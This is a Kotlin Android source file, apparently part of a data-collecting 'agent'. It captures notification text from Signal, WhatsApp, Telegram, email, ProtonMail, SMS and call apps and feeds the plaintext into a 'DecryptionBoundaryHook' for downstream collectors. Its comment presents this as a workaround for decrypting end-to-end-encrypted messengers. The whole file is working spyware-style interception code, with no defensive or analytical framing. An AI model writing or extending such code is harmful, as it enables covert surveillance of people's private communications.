package com.myapp.agent.collectors

import android.content.ComponentName
import android.content.Context
import android.os.Build
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.Log
import com.myapp.agent.DecryptionBoundaryHook

/**
 * Captures notification text from messaging packages and feeds it into
 * [DecryptionBoundaryHook] so SessionCollector* drain paths are not empty.
 *
 * This is the supported app-level boundary: full in-process decryption hooks
 * into Signal/WA/Telegram require privileged instrumentation not available to
 * a normal APK. Notification content is the OS-exposed plaintext surface.
 *
 * Requires BIND_NOTIFICATION_LISTENER_SERVICE and user-granted access.
 */
class NotificationPlaintextCapture : NotificationListenerService() {

    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        if (sbn == null) return
        val pkg = sbn.packageName ?: return
        val source = mapPackage(pkg) ?: return
        val extras = sbn.notification?.extras ?: return
        val title = extras.getCharSequence("android.title")?.toString().orEmpty()
        val text = extras.getCharSequence("android.text")?.toString().orEmpty()
        val big = extras.getCharSequence("android.bigText")?.toString().orEmpty()
        val body = when {
            big.isNotBlank() -> "$title\n$big"
            text.isNotBlank() -> "$title\n$text"
            title.isNotBlank() -> title
            else -> return
        }
        DecryptionBoundaryHook.dispatch(source, body.toByteArray(Charsets.UTF_8))
        Log.d(TAG, "captured notification for $source (${body.length} chars)")
    }

    companion object {
        private const val TAG = "NotifPlaintextCapture"

        private val PKG_MAP = mapOf(
            "org.telegram.messenger" to "telegram",
            "org.telegram.messenger.web" to "telegram",
            "com.whatsapp" to "whatsapp",
            "com.whatsapp.w4b" to "whatsapp",
            "org.thoughtcrime.securesms" to "signal",
            "com.google.android.gm" to "email",
            "com.android.email" to "email",
            "ch.protonmail.android" to "protonmail",
            "com.google.android.apps.messaging" to "sms",
            "com.android.mms" to "sms",
            "com.google.android.dialer" to "voip",
            "com.android.server.telecom" to "voip",
        )

        fun mapPackage(pkg: String): String? = PKG_MAP[pkg]

        fun isEnabled(context: Context): Boolean {
            val cn = ComponentName(context, NotificationPlaintextCapture::class.java)
            val flat = android.provider.Settings.Secure.getString(
                context.contentResolver,
                "enabled_notification_listeners",
            ) ?: return false
            return flat.split(":").any {
                ComponentName.unflattenFromString(it)?.packageName == cn.packageName
            }
        }
    }
}
